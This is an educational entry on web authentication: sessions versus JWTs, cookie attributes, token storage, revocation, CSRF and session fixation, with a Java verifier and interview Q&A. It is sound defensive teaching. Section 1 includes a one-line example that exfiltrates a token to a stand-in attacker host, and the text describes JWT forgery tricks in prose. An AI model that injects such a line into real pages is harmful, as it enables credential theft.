# 009 · Authentication: sessions vs tokens (JWT), cookies, storage

> **One-line summary:** After a login, every request has to prove again who sent it, either with an unguessable reference to state the server keeps (a session) or with signed claims the server can check without a lookup (a token such as a JWT); that choice, and where the browser keeps the credential, decides how you revoke access and which attacks you have to defend against.
> **Track:** BE · **Prerequisites:** [002 · HTTP fundamentals](../002-http-fundamentals/), [005 · HTTP headers and CORS](../005-http-headers-cors/), [008 · Validation and transformation](../008-validation/)

## 1. The problem

HTTP is stateless (entry 002): each request is a self-contained message, and nothing in the protocol links request 2 to request 1. A login form checks a password once. Every later request must carry something that lets the server conclude "this is still user 42". Four ways to get that wrong:

1. After login, the server sets a cookie `user_id=42` and trusts it. A user opens the browser's developer tools, changes it to `43`, and is now someone else. The credential was data the client controls, with nothing to stop a forgery.
2. A single-page app stores its access token in `localStorage` and sends it in an `Authorization` header. A compromised analytics script on the page runs `fetch("https://evil.example/?t=" + localStorage.token)`. The attacker now replays the token from their own machine for as long as it stays valid.
3. A service issues self-contained tokens that are valid for 30 days. A user's laptop is stolen; they change their password. Every server keeps accepting the stolen token, because nothing in it changed and no server checks anything else.
4. A banking app authenticates with a session cookie. The user, still signed in, visits another site that contains a hidden form posting to `https://bank.example/transfer`. The browser attaches the bank's cookie to that request automatically, and the transfer goes through.

Bug 1 is a forgeable credential. Bug 2 is a credential stored where page scripts can read it. Bug 3 is a credential the server can't take back. Bug 4 is a credential the browser sends on the attacker's behalf. Each design in this entry is a trade between these four.

## 2. From first principles

### 2.1 Authentication, then a per-request credential

*Authentication* answers "who is this?"; *authorization* (entry 011) answers "may they do this?". A login is usually one expensive authentication step (verify a password, a passkey or a third-party identity provider) that exchanges the primary credential for a cheaper *derived* credential. The client presents the derived credential on every later request.

Whoever holds the derived credential is treated as the user, so it's called a *bearer* credential (RFC 6750 uses the same word for OAuth tokens). That gives every design the same three requirements:

- **Unforgeable.** The client can't create or edit one that the server would accept (bug 1).
- **Unstealable, as far as possible.** It travels only over TLS, and as little code as possible can read it (bug 2).
- **Revocable.** The server can stop accepting it before it would naturally expire (bug 3).

There are two basic ways to make a credential unforgeable. Sections 2.2 and 2.3 cover them.

### 2.2 Server-side sessions: an unguessable reference

On login, the server generates a random *session ID*, stores a record `session_id → {user_id, created_at, expires_at, …}`, and sends the ID to the client. On every request, it looks the ID up. If the record exists and hasn't expired, the request belongs to that user.

The ID carries no information. It's unforgeable only because it's unguessable: OWASP's Session Management Cheat Sheet asks for at least 64 bits of entropy from a cryptographically secure random number generator (`SecureRandom` in Java). A counter or a timestamp fails, because an attacker can enumerate them.

Properties that follow directly from "the truth lives on the server":

- **Revocation is a delete.** Logout, "sign out everywhere", an admin disabling an account: remove the rows, and the next request fails. This fixes bug 3 by construction.
- **Every request costs a lookup.** With several application instances, the session store must be shared (a database table or Redis) or requests must stick to one instance. The store is now a dependency on the hot path.
- **The ID must change at login.** If an attacker can plant a known session ID in the victim's browser before login, and the server keeps that ID after authenticating, the attacker shares the authenticated session. This is *session fixation*. The fix is to issue a fresh ID whenever the privilege level changes, and always at login.
- **Store a hash, if the store might leak.** If the session table stores `SHA-256(session_id)` instead of the ID, a database dump doesn't hand out live sessions. A fast hash is fine here because the input already has high entropy. Passwords are different (entry 010).

### 2.3 Self-contained tokens: signed claims

The other approach puts the facts the server needs into the credential itself, and adds a cryptographic integrity check so the client can't edit them. A *JSON Web Token* (JWT, RFC 7519) in its common signed form (JWS compact serialization, RFC 7515) has three base64url segments separated by dots:

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyLTQyIiwic3YiOjAsImV4cCI6MTgwMDAwMDkwMH0.boWEZsyX4SPbxq1Cah4LQAYQd6TCg-Ds5eQY-U57cCQ
└────────────── header ────────────┘ └───────────────────── payload ──────────────────────┘ └──────────── signature ────────────────┘
{"alg":"HS256","typ":"JWT"}          {"sub":"user-42","sv":0,"exp":1800000900}               HMAC-SHA256(key, header + "." + payload)
```

(This exact token is what the code in §4 produces.) Almost every JWT starts with `eyJ`, because that's how `{"` encodes in base64url.

- **The signature covers `header.payload`.** Change one byte of either and the signature no longer matches. With **HS256**, the signature is an HMAC under a shared secret key: whoever can verify can also sign. With **RS256** or **ES256**, an identity provider signs with a private key and any service verifies with the public key, so verifiers can't mint tokens. Use the asymmetric algorithms when the signer and the verifiers are different parties.
- **Signed is not encrypted.** Anyone holding the token can decode the payload (the test `payloadIsReadableWithoutTheKey` does). Don't put anything in it the client shouldn't read. Encrypted tokens exist (JWE, RFC 7516) and Callwise uses one (§6), but most JWTs you'll meet are only signed.
- **Registered claims** (RFC 7519 §4.1) give the token a standard meaning: `sub` (subject, the user), `exp` (expiry), `nbf` (not before), `iat` (issued at), `iss` (issuer), `aud` (audience, the service it's meant for) and `jti` (a unique ID).

**Verification order.** A verifier should (1) accept only the algorithm it expects, (2) verify the signature, and only then (3) trust and check the claims: `exp` and `nbf` against the clock, `iss` and `aud` against its own configuration. RFC 8725 (JWT Best Current Practices) exists largely because libraries got step 1 wrong. Two famous failures:

- **`"alg":"none"`.** RFC 7518 defines an "unsecured" JWT with an empty signature. A verifier that reads the algorithm from the token's own header and honors `none` accepts any payload at all.
- **Algorithm confusion.** A server expects RS256 and verifies with its RSA public key. An attacker sends `"alg":"HS256"` and signs with HMAC, using the *public key bytes* as the HMAC secret. A library that picks the algorithm from the header computes the same HMAC and accepts the token.

Both disappear when the verifier decides the algorithm from its own configuration and never from the token.

**The revocation problem.** A signed token's validity is a pure function of its bytes, the key and the clock. A server that checks nothing else can't revoke it: the stolen token from bug 3 stays valid until `exp`. Every fix adds back some server-side state:

| Fix | How it works | Cost |
|---|---|---|
| Short expiry + refresh token | Access token lives minutes. A long-lived *refresh token*, stored server-side, gets new access tokens. Revoke the refresh token, and access ends within one access-token lifetime. | A lookup per refresh, not per request. Still a window of minutes. |
| Denylist | Store the `jti` of revoked tokens until they expire. | A lookup per request, but against a small set. |
| Version counter | Put a per-user `session_version` in the token. Revoking means incrementing the column. Compare on each request. | A lookup per request. Revokes all of a user's sessions at once, never just one device. |

The last row is exactly what Callwise does (§6). Notice what it means: once a request checks the database anyway, the token is no longer "stateless", and you're paying for a session lookup while also living with signed-token pitfalls. That's not a mistake (the token still carries the user ID and works in places with no database access), but it should be a conscious choice.

**Refresh-token rotation.** The OAuth 2.0 Security Best Current Practice (RFC 9700) recommends that public clients either bind refresh tokens to the client or rotate them: every refresh returns a new refresh token and invalidates the old one. If an old refresh token is ever presented again, two parties hold copies of it, so the server revokes the whole chain. A thief who steals one refresh token gets at most one use before the legitimate client's next refresh reveals the theft.

### 2.4 Two separate questions: what the credential is, and how it travels

"Sessions vs JWT" gets conflated with "cookies vs headers". They're independent choices:

| | Sent in a cookie | Sent in `Authorization: Bearer …` |
|---|---|---|
| **Opaque ID (session)** | Classic web app (`JSESSIONID`) | GitHub personal access tokens, many OAuth access tokens |
| **Signed token (JWT)** | Callwise, Auth.js's `jwt` strategy | SPAs and mobile apps calling an API, service-to-service calls |

The transport decides which of bugs 2 and 4 you're exposed to.

**Cookies are ambient.** The browser attaches a cookie to every request to its domain, including requests a different site triggers (bug 4, cross-site request forgery or CSRF). In exchange, the cookie can be hidden from JavaScript. The attributes that matter (RFC 6265, plus the RFC 6265bis draft for `SameSite` and name prefixes):

- **`HttpOnly`**: `document.cookie` can't read it. An XSS payload can't copy the credential to the attacker's machine (bug 2).
- **`Secure`**: sent only over HTTPS, so it never crosses the network in cleartext.
- **`SameSite=Lax`** (or `Strict`): not sent on cross-site subresource requests or cross-site `POST`s. `Lax` still sends it on top-level `GET` navigations, so following a link from another site keeps the user signed in. Chrome treats a cookie without the attribute as `Lax`, but not every browser does, so set it explicitly.
- **`__Host-` name prefix**: the browser rejects the cookie unless it's `Secure`, has `Path=/` and has no `Domain`. Another subdomain can then neither set nor overwrite it.
- **`Max-Age` / `Expires`**: without them, it's a session cookie that disappears when the browser closes.

`SameSite` is about the *site* (scheme plus registrable domain, such as `https://example.com`), not the *origin*. A request from `https://blog.example.com` to `https://app.example.com` is same-site, so a compromised subdomain can still forge requests. `SameSite` is a strong layer, not a complete CSRF defense: state-changing endpoints should also use `POST` (never `GET`, entry 003) and check either an anti-CSRF token or the `Origin` header.

**Headers are explicit.** A cross-site form can't add an `Authorization` header, and CORS (entry 005) stops cross-origin scripts from adding one without the API's consent. So header-based auth has no CSRF problem. The price: JavaScript must hold the token to attach it, so it lives somewhere scripts can read.

| Where the browser keeps it | Readable by injected script? | Sent automatically? | Survives a reload? |
|---|---|---|---|
| `HttpOnly` cookie | No | Yes (CSRF needs handling) | Yes |
| `localStorage` | Yes (stolen with one line) | No | Yes, indefinitely |
| `sessionStorage` | Yes | No | Per tab, until it closes |
| JavaScript memory | Yes, while the page runs | No | No (needs a refresh flow) |

None of these survives XSS. An attacker who runs script in the page can send requests *as the user* from inside that page, whatever the storage. What `HttpOnly` changes is the blast radius: the attacker acts only while the victim's tab is open, and can't take the credential away to replay later. That's why OWASP's HTML5 Security Cheat Sheet says not to keep session identifiers in `localStorage`, and why many SPAs use an `HttpOnly` cookie for the refresh token with a short-lived access token held in memory.

### Self-check

- A JWT's payload says `"role":"user"`. An attacker base64url-decodes it, changes it to `"admin"`, re-encodes it and sends it. What stops this, and what single verifier mistake would let it through?
- Why must a server issue a new session ID at login, even though the old one was already random?
- You move a token from `localStorage` to an `HttpOnly` cookie. Which attack got harder, which attack did you just become exposed to, and what do you add to cover it?

<details>
<summary>Answers</summary>

- The signature covers the payload, and the attacker doesn't have the key, so the recomputed signature won't match. The mistake that defeats it is letting the token choose its algorithm: with `"alg":"none"` honored, the attacker drops the signature entirely; with algorithm confusion, they sign with HMAC using a public key. The verifier must pin the algorithm from its own configuration.
- Randomness protects against guessing, not against planting. If an attacker gets their own session ID into the victim's browser (session fixation) and the server keeps that ID after the victim logs in, the attacker's copy becomes authenticated. A fresh ID at login breaks the link between the pre-login ID and the authenticated session.
- Exfiltration through XSS got harder: script can no longer read the token and replay it elsewhere. CSRF is the new exposure, because the browser now attaches the credential to cross-site requests. Cover it with `SameSite=Lax` or `Strict`, state changes only on non-`GET` methods, and an anti-CSRF token or `Origin` check.

</details>

## 3. Diagram

The same authenticated request, with a session and with a self-contained token:

```mermaid
sequenceDiagram
    participant B as Browser
    participant S as Server
    participant Store as Session store
    Note over B,Store: Server-side session
    B->>S: POST /login (email, password)
    S->>Store: INSERT session id, user 42, expires
    S-->>B: Set-Cookie sid=random, HttpOnly, Secure, SameSite=Lax
    B->>S: GET /orders (Cookie sid=...)
    S->>Store: SELECT session by id
    Store-->>S: user 42, not expired
    S-->>B: 200 orders of user 42
    Note over B,Store: Signed token
    B->>S: POST /login (email, password)
    S-->>B: token = header.payload.HMAC(key)
    B->>S: GET /orders (Authorization Bearer token)
    Note over S: pin alg, verify signature, check exp, iss, aud. No lookup
    S-->>B: 200 orders of user 42
```

Access and refresh tokens with rotation and reuse detection:

```mermaid
flowchart TD
    A["Request with access token"] --> B{"Signature valid and not expired?"}
    B -->|"yes"| C["Serve the request"]
    B -->|"expired"| D["Client sends refresh token R1"]
    D --> E{"R1 is the current token in its family?"}
    E -->|"yes"| F["Issue new access token and R2. Mark R1 used"]
    F --> A
    E -->|"R1 was already used"| G["Reuse means theft: revoke the whole family"]
    G --> H["401: sign in again"]
    E -->|"unknown or revoked"| H
```

## 4. Code

[`Tokens.java`](../../code/src/main/java/foundations/e009_authentication/Tokens.java) is a minimal HS256 JWT issuer and verifier in about 45 lines of code (70 with imports and comments), using only `javax.crypto.Mac` and `java.util.Base64`. It's for seeing the mechanism; in production, use a maintained library such as Nimbus JOSE + JWT, which is what Spring Security uses. Test: [`TokensTest.java`](../../code/src/test/java/foundations/e009_authentication/TokensTest.java).

The verifier's order is the whole point:

```java
String[] parts = token.split("\\.", -1);
if (parts.length != 3 || !parts[0].equals(HEADER)) throw new IllegalArgumentException("unexpected header");
byte[] expected = hmac(parts[0] + "." + parts[1]);
if (!MessageDigest.isEqual(expected, Base64.getUrlDecoder().decode(parts[2]))) {
    throw new IllegalArgumentException("bad signature");
}
// Only now is the payload trusted: these bytes were produced by someone holding the key.
```

- **The header is compared to a constant.** The verifier never reads `alg` out of the token, so `"alg":"none"` and algorithm confusion are impossible. The test `algNoneIsRejected` sends an unsigned token and gets "unexpected header".
- **The signature is checked before the payload is parsed.** Until the MAC matches, the payload is attacker-controlled bytes. `editingThePayloadBreaksTheSignature` changes `sub` to `admin` and keeps the old signature.
- **`MessageDigest.isEqual`, not `Arrays.equals`.** `Arrays.equals` returns at the first mismatching byte, so response time leaks how many leading bytes of a guessed MAC are right. `isEqual` takes time independent of where the arrays differ.
- **The key must be at least 32 bytes.** RFC 7518 §3.2 requires an HS256 key at least as long as the SHA-256 output. A short, human-chosen secret can be brute-forced offline from a single captured token, because the attacker can test guesses against the signature without talking to the server.
- **`exp` is checked last and is exclusive.** `expiryIsExclusive` shows a token valid at `exp - 1` and rejected at `exp`, matching RFC 7519 §4.1.4 ("on or after").

The payload uses a fixed format, read back with a regex. That's acceptable only because the signature has already proven that this code wrote it. Real tokens need a JSON parser and claims such as `iss` and `aud`.

`validSignatureDoesNotMeanTheSessionIsLive` demonstrates the revocation problem from §2.3. It issues a token with `sv = 0`, then bumps the user's version to `1` the way a password change would. `verify` still succeeds, because nothing about the token changed. Only comparing `claims.sv()` with the stored version notices the revocation.

Run the tests:

```bash
cd code
./gradlew test --tests 'foundations.e009_authentication.*'
```

### Self-check

- What would go wrong if `verify` parsed the payload and checked `exp` *before* checking the signature?
- Why does the test with a different 32-byte key fail with "bad signature" rather than an exception from the HMAC itself?
- The class pins HS256. You now need three services to verify tokens that only an auth service may issue. What changes?

<details>
<summary>Answers</summary>

- Expiry itself would be harmless to check early, but the habit is the bug: any decision made on unverified claims is a decision made on attacker input. A malformed or oversized payload would also reach the parser before authentication, which is extra attack surface. Verify first, then trust.
- HMAC accepts any key. The other key produces a perfectly valid MAC; it's just a different 32 bytes, so `isEqual` returns false. A signature check can only say "same key or not", never which key was used.
- With HS256, every verifier holds the secret and could mint tokens. Switch to RS256 or ES256: the auth service keeps the private key, and the others get only the public key, usually published as a JWKS document (RFC 7517) so keys can be rotated. Each verifier still pins the algorithm and checks `iss` and `aud`.

</details>

## 5. Trade-offs and failure modes

**Sessions are simpler than they look, and tokens are harder.** A session store plus an `HttpOnly` cookie handles revocation, logout and "active devices" lists with ordinary database rows. Tokens make sense when verifiers can't reach the session store or shouldn't depend on it: many services verifying one identity provider's tokens, mobile and third-party API clients, or edge code without database access. "JWTs scale better" is rarely the deciding factor; a session lookup is a primary-key read, and Redis does millions of those.

**Token expiry is a security setting.** A 30-day access token is a 30-day theft window unless something else is checked. Short access tokens (minutes) plus revocable refresh tokens bound the window. The cost is client complexity: refresh flows, retries, and race conditions when two tabs refresh at once.

**Token size.** Every claim you add travels on every request. A cookie should stay under 4096 bytes, the minimum RFC 6265 asks browsers to support. Embedding permissions in the token also makes them stale: a role removed in the database still appears in every unexpired token.

**Clock skew.** `exp` and `nbf` compare against the verifier's clock. Servers whose clocks drift reject fresh tokens or accept expired ones. Libraries allow a small leeway; Spring Security's default is 60 seconds.

**Key management.** A leaked HS256 secret lets anyone mint tokens for any user, and rotating it logs everyone out unless verifiers accept the old and new keys during a transition. Asymmetric keys with key IDs (`kid`) and a published key set make rotation routine.

**Logout that isn't.** Deleting a token from the client, or clearing the cookie, doesn't invalidate it. A copy taken earlier still works. Logout must change server-side state (delete the session, revoke the refresh token, bump a version) to mean anything.

**Error responses.** A missing or invalid credential is `401 Unauthorized`, with a `WWW-Authenticate` header naming the scheme; a valid credential without permission is `403` (entry 004). Login errors should say "invalid email or password" for both cases, so the form can't be used to enumerate accounts, and login must be rate-limited, because it's an oracle for password guessing.

## 6. In the real world

**Callwise.** Callwise uses Auth.js v5 with the `jwt` session strategy, so the session lives in a cookie rather than a database table, plus a version counter for revocation.

- [`src/lib/auth/edge-config.ts`](https://github.com/sanjaysathyarapu/callwise/blob/main/src/lib/auth/edge-config.ts) sets `session: { strategy: "jwt" }`. Its `jwt` callback copies the user ID and an `sv` claim into the token at sign-in; its `session` callback exposes them to server code.
- [`src/lib/auth/config.ts`](https://github.com/sanjaysathyarapu/callwise/blob/main/src/lib/auth/config.ts) is the login step from §2.1: the Credentials provider looks the user up by lowercased email (entry 008), checks the password with bcrypt (entry 010), and returns `sv: user.sessionVersion` to be embedded in the token.
- By default, Auth.js doesn't just sign this token, it **encrypts** it as a JWE with `A256CBC-HS512` under a key derived from `AUTH_SECRET`, so the client can't read the claims either. It sets the cookie `authjs.session-token` (with the `__Secure-` prefix over HTTPS) as `HttpOnly` and `SameSite=Lax`, and the session lasts 30 days by default. That's the cookie column of the §2.4 table: no `localStorage`, and CSRF partly handled by `SameSite`.
- The 30-day lifetime is the bug 3 problem, and [`src/lib/data/index.ts`](https://github.com/sanjaysathyarapu/callwise/blob/main/src/lib/data/index.ts) is the fix: `getCurrentUser()` reads the user's row and returns `null` when `row.sessionVersion !== session.user.sv`. [`src/lib/actions/account.ts`](https://github.com/sanjaysathyarapu/callwise/blob/main/src/lib/actions/account.ts) increments `session_version` on a password change and in `signOutEverywhereAction`. This is the version-counter row of the §2.3 table, including its limit: a revocation signs out every device at once.
- [`src/proxy.ts`](https://github.com/sanjaysathyarapu/callwise/blob/main/src/proxy.ts) gates the app routes using only the token, because it runs with the edge-safe config and has no database access. A revoked but unexpired token therefore gets past the proxy's redirect. That's why the project's rules say to always authorize with `getCurrentUser()` / `requireUser()` and never with raw `auth()`: the proxy is a fast first filter, and the database check is the real authorization.

**A typical Spring Boot service.** Spring Security defaults to server-side sessions: after form login, the `SecurityContext` is stored in the `HttpSession`, identified by a `JSESSIONID` cookie, and session fixation protection changes the session ID on authentication. Spring Session moves the session store into Redis or a JDBC table so any instance can serve any request. An API that accepts tokens instead is configured as an OAuth 2.0 resource server (`http.oauth2ResourceServer(o -> o.jwt(...))`): a `JwtDecoder` checks the signature against the issuer's keys plus the `exp` and `nbf` timestamps, and validates `iss` when the decoder is built from the issuer's location. CSRF protection is on by default, and is commonly disabled only for stateless APIs that authenticate with headers.

**Well-known systems.** OpenID Connect ID tokens are always JWTs; OAuth access tokens may be opaque or JWTs (RFC 9068 profiles the JWT form). An API that receives opaque tokens asks the authorization server about them through token introspection (RFC 7662), which is a session lookup over HTTP. GitHub personal access tokens are opaque bearer tokens sent in a header, with a recognizable prefix such as `ghp_` so secret scanners can spot leaked ones.

## 7. Interview Q&A

**Q:** What's the difference between session-based and token-based authentication?
**A:** With sessions, the server keeps state: it gives the client a random, unguessable ID and looks it up on every request, so revocation is just deleting the record. With self-contained tokens like JWTs, the claims travel in the credential and are protected by a signature, so any service with the key can verify a request without a lookup. The price is revocation: a signed token stays valid until it expires unless the server checks extra state, such as a denylist, a version counter, or a refresh token that it can revoke. Sessions suit a single web app with a shared store; tokens suit verifiers that can't share a store, such as many services trusting one identity provider.

**Q:** Is a JWT secure? What can go wrong?
**A:** A JWT is only as secure as its verification. The payload is base64url, not encrypted, so it must not contain secrets. The verifier must pin the algorithm in its own configuration, or attackers use `"alg":"none"` or RS256-to-HS256 confusion to forge tokens. It must check `exp`, `iss` and `aud`, use a strong key (at least 256 bits for HS256), and compare signatures in constant time. Long expiries make stolen tokens useful for a long time, so pair short access tokens with revocable refresh tokens. RFC 8725 collects these rules.

**Q:** Where should a web app store its auth token: `localStorage` or a cookie?
**A:** Prefer an `HttpOnly`, `Secure`, `SameSite=Lax` or `Strict` cookie, ideally with the `__Host-` prefix. Script on the page can't read it, so an XSS bug can't copy it out and replay it later; with `localStorage`, one line of injected JavaScript exfiltrates it. The trade-off is that cookies are sent automatically, so you must defend against CSRF with `SameSite`, non-`GET` state changes, and an anti-CSRF token or `Origin` check. Neither option survives XSS completely: injected script can still make requests from the victim's page while it's open.

**Q:** How do you log a user out of all devices if you use JWTs?
**A:** Add server-side state, because the tokens themselves can't be recalled. The simplest is a per-user version number embedded in each token: increment it in the database, and reject any token whose version doesn't match on the next request. With short-lived access tokens, you can instead revoke all of the user's refresh tokens and accept that access ends within one access-token lifetime. Either way, logout means changing state on the server; deleting the token on the client doesn't affect copies.

**Q:** What is session fixation and how do you prevent it?
**A:** The attacker obtains a valid session ID, gets it into the victim's browser (through a crafted link or a cookie set from a compromised subdomain), and waits for the victim to log in. If the server keeps the same ID after authentication, the attacker's copy is now an authenticated session. The fix is to issue a fresh session ID at login and on any privilege change, and to invalidate the old one. Spring Security does this by default by changing the session ID on authentication. The `__Host-` cookie prefix also stops sibling subdomains from planting the cookie.

## 8. References

- RFC 7519, *JSON Web Token (JWT)*: registered claims (§4.1), `exp` (§4.1.4). https://www.rfc-editor.org/rfc/rfc7519
- RFC 7515, *JSON Web Signature (JWS)*: compact serialization. https://www.rfc-editor.org/rfc/rfc7515
- RFC 7516, *JSON Web Encryption (JWE)*. https://www.rfc-editor.org/rfc/rfc7516
- RFC 7517, *JSON Web Key (JWK)*: key sets. https://www.rfc-editor.org/rfc/rfc7517
- RFC 7518, *JSON Web Algorithms (JWA)*: HMAC key size (§3.2), unsecured JWS `none` (§3.6). https://www.rfc-editor.org/rfc/rfc7518
- RFC 8725, *JSON Web Token Best Current Practices*. https://www.rfc-editor.org/rfc/rfc8725
- RFC 6265, *HTTP State Management Mechanism*: `Secure` and `HttpOnly`, implementation limits (§6.1). https://www.rfc-editor.org/rfc/rfc6265
- IETF HTTP WG, *Cookies: HTTP State Management Mechanism* (RFC 6265bis, Internet-Draft): `SameSite`, `__Host-` and `__Secure-` prefixes. https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/
- RFC 6750, *OAuth 2.0 Bearer Token Usage*. https://www.rfc-editor.org/rfc/rfc6750
- RFC 9700, *Best Current Practice for OAuth 2.0 Security*: refresh-token rotation and reuse detection. https://www.rfc-editor.org/rfc/rfc9700
- RFC 7662, *OAuth 2.0 Token Introspection*. https://www.rfc-editor.org/rfc/rfc7662
- RFC 9068, *JSON Web Token (JWT) Profile for OAuth 2.0 Access Tokens*. https://www.rfc-editor.org/rfc/rfc9068
- OWASP, *Session Management Cheat Sheet*: session ID entropy, cookie attributes, session fixation. https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html
- OWASP, *HTML5 Security Cheat Sheet*: local storage and session identifiers. https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html
- OWASP, *JSON Web Token for Java Cheat Sheet*: the `none` algorithm, token sidejacking, revocation. https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html
- OWASP, *Cross-Site Request Forgery Prevention Cheat Sheet*. https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- Auth.js documentation, session strategies and JWT handling (the encryption and cookie defaults above were checked against `@auth/core` source). https://authjs.dev/concepts/session-strategies
- Spring Security reference: session management, OAuth 2.0 resource server JWT. https://docs.spring.io/spring-security/reference/servlet/authentication/session-management.html · https://docs.spring.io/spring-security/reference/servlet/oauth2/resource-server/jwt.html
- Java SE 21 API: `javax.crypto.Mac`, `java.security.MessageDigest.isEqual`, `java.util.Base64`. https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/security/MessageDigest.html
